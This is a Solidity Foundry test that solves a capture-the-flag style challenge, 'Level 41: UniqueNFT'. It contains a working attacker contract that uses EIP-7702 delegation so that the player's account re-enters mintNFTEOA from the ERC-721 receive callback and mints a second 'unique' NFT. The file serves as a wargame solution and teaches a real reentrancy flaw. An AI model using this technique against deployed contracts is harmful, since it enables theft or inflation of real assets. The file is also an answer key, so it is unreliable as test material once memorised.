// SPDX-License-Identifier: MIT
pragma solidity 0.8.30;

import {Test} from "forge-std/Test.sol";
import {UniqueNFTFactory} from "../src/levels/UniqueNFTFactory.sol";
import {UniqueNFT} from "../src/levels/UniqueNFT.sol";

// 攻击合约：作为 player EOA 的 delegate（EIP-7702）
// nft 用 immutable（delegated 执行时 storage 是 player EOA 的，普通 storage 读不到）
contract UniqueNFTAttacker {
    UniqueNFT public immutable nft;
    bool public reentered;

    constructor(UniqueNFT _nft) {
        nft = _nft;
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (!reentered) {
            reentered = true;
            // 重入：第一个 NFT 尚未落账（check 在 mint 前），balanceOf 仍为 0
            // msg.sender/tx.origin 都是 player EOA → mintNFTEOA 检查通过
            nft.mintNFTEOA();
        }
        return this.onERC721Received.selector;
    }
}

// Level 41: UniqueNFT —— EIP-7702 delegated EOA 重入
// mintNFTEOA 无 nonReentrant + _mintNFT 先 check 后 mint → check 回调里重入再铸一个
// player delegate 到攻击合约后 code.length > 0 → checkOnERC721Received 触发回调
contract Level41_UniqueNFT_Test is Test {
    UniqueNFTFactory public factory;
    UniqueNFT public instance;

    address public player;
    uint256 public playerKey;

    function setUp() public {
        (player, playerKey) = makeAddrAndKey("Player");
        factory = new UniqueNFTFactory();
        instance = UniqueNFT(factory.createInstance(player));
        assertEq(instance.balanceOf(player), 0, "player should start with no NFTs");
    }

    function test_Solve() public {
        // ① player EOA delegate 到攻击合约（EIP-7702）
        UniqueNFTAttacker attacker = new UniqueNFTAttacker(instance);
        vm.signAndAttachDelegation(address(attacker), playerKey);

        // ② player 直接铸（tx.origin == msg.sender == player）
        vm.prank(player, player);
        instance.mintNFTEOA();

        assertEq(instance.balanceOf(player), 2, "player should hold 2 NFTs");
        assertTrue(
            factory.validateInstance(payable(address(instance)), player),
            "level 41 not cleared"
        );
    }
}
